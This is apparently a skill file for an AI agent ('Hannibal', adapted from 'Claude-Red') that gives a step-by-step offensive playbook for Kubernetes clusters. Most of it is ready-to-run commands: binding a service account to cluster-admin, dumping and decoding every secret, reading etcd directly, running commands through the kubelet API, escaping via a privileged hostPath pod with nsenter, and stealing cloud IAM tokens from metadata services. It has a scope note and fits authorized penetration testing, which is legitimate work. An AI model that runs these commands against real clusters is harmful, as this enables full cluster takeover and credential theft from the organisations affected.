---
name: offensive-k8s-attacks
description: 'Attacks Kubernetes clusters from an initial pod foothold through full
  cluster compromise. Covers service-account token theft and impersonation, RBAC
  misconfiguration exploitation (wildcard permissions, escalate/bind verbs, cluster-admin
  binding), direct etcd access for plaintext secret extraction, kubelet API abuse on
  port 10250 for cross-pod command execution bypassing the API server, pod escape via
  hostPID/hostNetwork/hostPath volume mounts, Kubernetes secrets enumeration and base64
  decoding, admission controller bypass (failurePolicy=Ignore, static pod injection),
  network policy bypass (DNS tunneling, hostNetwork pods, metadata service), cloud
  metadata credential theft from pods on EKS/GKE/AKS (IMDS, IRSA, Workload Identity),
  and persistence via DaemonSet deployment and CRD/operator abuse. Use when assessing
  Kubernetes clusters, attacking from within a compromised pod, exploiting RBAC or
  kubelet misconfigurations, or performing cloud-native lateral movement. Activates
  for kubectl, kube-hunter, peirates, kubeaudit, kubeletctl, RBAC escalation, etcd
  dump, pod escape, cloud metadata from pod, container administration command.

  '
domain: cybersecurity
subdomain: cloud-security
tags:
- kubernetes
- RBAC
- etcd
- kubelet
- pod-escape
- cloud-metadata
- container
- ATT&CK-T1609
- ATT&CK-T1610
- ATT&CK-T1613
- ATT&CK-T1552.007
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) -- re-authored for Hannibal'
license: MIT
mitre_attack:
- T1609
- T1610
- T1613
- T1552.007
- T1078.004
related_skills:
- offensive-container-escape
- offensive-cicd-secrets
- offensive-k8s-attacks
- offensive-lateral-movement
---
# Offensive: Kubernetes Cluster Attacks

## When to Use

Use this skill when you have any level of access to a Kubernetes cluster -- a shell inside a
pod, a stolen kubeconfig, a leaked service-account token, or an exposed API server -- and
need to escalate privileges, move laterally, extract secrets, or pivot into the underlying
cloud infrastructure.

Kubernetes security relies on RBAC policies, pod security standards, network policies,
admission controllers, and cloud IAM integration. Each misconfiguration is an escalation
vector. The highest-value targets are service accounts bound to cluster-admin, etcd with
encryption-at-rest disabled, kubelet APIs exposed without authn/authz, and pods running
with hostPID/hostNetwork/hostPath or privileged mode.

**Authorization:** Kubernetes cluster attacks affect shared infrastructure. Confirm the
cluster, namespaces, and cloud accounts are explicitly in scope. Pod escape and cloud
metadata pivots cross trust boundaries -- verify these are permitted.

## Prerequisites

- `kubectl` or `curl` (API interaction from within a pod using the mounted token)
- kube-hunter, peirates, kubeaudit, kdigger, kubeletctl (enumeration and exploitation)
- `etcdctl` (if etcd is reachable)
- Cloud CLI (aws, gcloud, az) for metadata/IAM pivots
- Network access to the API server (tcp/6443), kubelet (tcp/10250), or etcd (tcp/2379)

## The Trust-Boundary Gate (read first -- non-negotiable)

**A locked-down Kubernetes cluster with least-privilege RBAC, Pod Security Admission
(restricted), encrypted etcd, disabled kubelet anonymous auth, and network policies is
not trivially exploitable.** This is the grounding discipline: do not report "cluster
compromised" unless you actually escalated or extracted.

**NOT an attack result:**
- Merely reading `kubectl auth can-i --list` and seeing limited permissions -- that is
  RBAC working as designed.
- Observing the API server on 6443 -- that is expected. An open port is not a finding.
- Decoding a service-account token from a pod -- every pod has one; the question is
  what it can do.

**IS an attack result:**
- Creating a clusterrolebinding to cluster-admin from a non-admin service account.
- Reading secrets from kube-system or other namespaces via RBAC gaps or etcd access.
- Escaping a pod to the node via hostPID/nsenter and reading host /etc/shadow.
- Stealing cloud IAM credentials from the metadata service and accessing cloud resources.

## Workflow

### Step 1 -- Determine position and enumerate permissions

```bash
# Confirm you are inside a pod
ls /var/run/secrets/kubernetes.io/serviceaccount/
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace

# Set up API access with the mounted token
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
APISERVER="https://${KUBERNETES_SERVICE_HOST}:${KUBERNETES_SERVICE_PORT}"

# Check your permissions
kubectl auth can-i --list 2>/dev/null || \
  curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
    "$APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" \
    -X POST -H "Content-Type: application/json" \
    -d '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"default"}}'

# Key checks
kubectl auth can-i create pods
kubectl auth can-i get secrets --all-namespaces
kubectl auth can-i create clusterrolebindings
kubectl auth can-i '*' '*'
```

### Step 2 -- Exploit RBAC misconfigurations

```bash
# Find service accounts bound to cluster-admin
kubectl get clusterrolebindings -o json | python3 -c "
import json, sys
data = json.load(sys.stdin)
for b in data['items']:
    if b.get('roleRef', {}).get('name') == 'cluster-admin':
        for s in (b.get('subjects') or []):
            print(f\"cluster-admin: {s.get('kind')}/{s.get('namespace','')}/{s.get('name')}\")
"

# If you can create rolebindings, bind yourself to cluster-admin
kubectl create clusterrolebinding pwn \
  --clusterrole=cluster-admin \
  --serviceaccount=default:default

# If you can patch existing bindings, inject your SA
kubectl patch clusterrolebinding existing-binding -p \
  '{"subjects":[{"kind":"ServiceAccount","name":"default","namespace":"default"}]}'
```

### Step 3 -- Extract secrets

```bash
# Enumerate and decode all secrets
kubectl get secrets -A -o json | python3 -c "
import json, sys, base64
data = json.load(sys.stdin)
for s in data['items']:
    name = s['metadata']['name']
    ns = s['metadata']['namespace']
    for k, v in (s.get('data') or {}).items():
        decoded = base64.b64decode(v).decode('utf-8', 'replace')
        if any(x in k.lower() for x in ['pass','key','token','secret','cert']):
            print(f'{ns}/{name} -> {k}: {decoded[:80]}')
"

# Direct etcd access (if reachable -- bypasses RBAC entirely)
ETCDCTL_API=3 etcdctl \
  --endpoints=https://ETCD_IP:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  get /registry/secrets --prefix --keys-only | head -30
```

### Step 4 -- Exploit kubelet API for cross-pod execution

```bash
# Kubelet on 10250 allows command execution in any pod on the node
# This bypasses API server RBAC entirely
kubeletctl -s NODE_IP pods
kubeletctl -s NODE_IP scan rce

# Execute in a target pod via the kubelet run endpoint
curl -sk "https://NODE_IP:10250/run/NAMESPACE/POD/CONTAINER" \
  -H "Authorization: Bearer $TOKEN" \
  -d "cmd=cat /var/run/secrets/kubernetes.io/serviceaccount/token"
```

### Step 5 -- Pod escape via privileged configuration

```bash
# Deploy a privileged pod with host access (if you can create pods)
cat <<'EOF' | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: pwn-pod
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: pwn
    image: alpine
    command: ["sleep", "3600"]
    securityContext:
      privileged: true
    volumeMounts:
    - name: host
      mountPath: /host
  volumes:
  - name: host
    hostPath:
      path: /
  tolerations:
  - operator: Exists
EOF

kubectl exec -it pwn-pod -- nsenter -t 1 -m -u -i -n -p -- bash
```

### Step 6 -- Pivot to cloud via metadata service

```bash
# AWS EKS -- instance metadata
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
# IRSA -- IAM Roles for Service Accounts
cat $AWS_WEB_IDENTITY_TOKEN_FILE
aws sts assume-role-with-web-identity \
  --role-arn "$AWS_ROLE_ARN" --role-session-name pwn \
  --web-identity-token "$(cat $AWS_WEB_IDENTITY_TOKEN_FILE)"

# GCP GKE -- metadata server
curl -s -H "Metadata-Flavor: Google" \
  "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token"

# Azure AKS -- managed identity
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
```

## RBAC Escalation Reference

| Verb / Resource | Escalation Path |
|-----------------|-----------------|
| `create pods` | Deploy privileged pod with hostPID/hostPath |
| `create clusterrolebindings` | Bind any SA to cluster-admin |
| `escalate clusterroles` | Grant permissions you do not hold |
| `impersonate serviceaccounts` | Act as any SA in the cluster |
| `get secrets` (all ns) | Read all credentials and tokens |
| `create pods/exec` | Shell into any running pod |
| `patch daemonsets` (kube-system) | Inject code on every node |

## Validation Gate (before reporting)

1. **What did you actually achieve?** Cluster-admin access (show the binding), secrets
   recovered (show decoded values), node-level shell (show hostname/id), cloud IAM
   credentials used (show sts get-caller-identity). A permission listing alone is
   informational, not a finding.
2. **What does the victim lose?** Full cluster control (all workloads, secrets,
   network) vs. single-namespace read (limited). Cloud pivot means the blast radius
   extends beyond Kubernetes -- state this explicitly.
3. **Reproducible in scope?** The RBAC gap, kubelet exposure, or metadata path is
   documented, the cluster is in scope, and another operator can repeat the chain.

## Key Concepts

| Term | Definition |
|------|-----------|
| **RBAC** | Role-Based Access Control -- Kubernetes authz model binding subjects to verbs on resources |
| **Service Account Token** | JWT mounted at /var/run/secrets/ in every pod; identifies the pod to the API server |
| **kubelet** | Node agent on 10250; allows pod exec that bypasses API server RBAC if authn is weak |
| **etcd** | Key-value store holding all cluster state including secrets in plaintext (unless encrypted at rest) |
| **hostPID / hostPath** | Pod spec fields that break namespace isolation and expose the host kernel/filesystem |
| **IMDS** | Instance Metadata Service (169.254.169.254) -- cloud credential source accessible from pods |

## Tools & Systems

- **kubectl** -- primary Kubernetes API client for enumeration and exploitation
- **kube-hunter** -- active scanner for common Kubernetes misconfigurations
- **peirates** -- Kubernetes-focused penetration tool (in-pod enumeration and exploitation)
- **kubeaudit** -- audit tool for RBAC, pod security, and network policy gaps
- **kubeletctl** -- direct kubelet API interaction for pod listing and RCE
- **etcdctl** -- etcd client for direct secret extraction bypassing RBAC

## Common Pitfalls

- **Treating a limited service-account token as a finding.** Every pod has one. The
  finding is what the token can do -- test it with `auth can-i --list`.
- **Assuming kubelet 10250 is always exploitable.** Modern clusters enforce authn/authz
  on the kubelet; anonymous access is disabled by default since 1.16.
- **Forgetting etcd encryption at rest.** If enabled, raw etcd reads return ciphertext.
  Check the API server `--encryption-provider-config` flag.
- **Ignoring cloud metadata restrictions.** EKS can disable IMDS for pods; GKE Workload
  Identity blocks the metadata endpoint. Test before assuming access.
- **Deploying noisy DaemonSets without checking for Falco/runtime monitoring.** Runtime
  security tools detect privileged pod creation and nsenter usage immediately.

## Related Skills & Chains

- **offensive-container-escape** -- once inside a pod, container escape techniques
  (cgroup release_agent, Docker socket, CVE-2019-5736) reach the node.
- **offensive-cicd-secrets** -- Kubernetes service-account tokens often have access
  to CI/CD secrets managers; chain for credential pivoting.
- **offensive-lateral-movement** -- after escaping to a node, standard lateral
  movement techniques apply to the underlying infrastructure.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from the
Microsoft Kubernetes Threat Matrix, NSA/CISA Kubernetes Hardening Guide (2022), and
public research by Aqua Security, CyberArk, and Palo Alto Unit 42.*
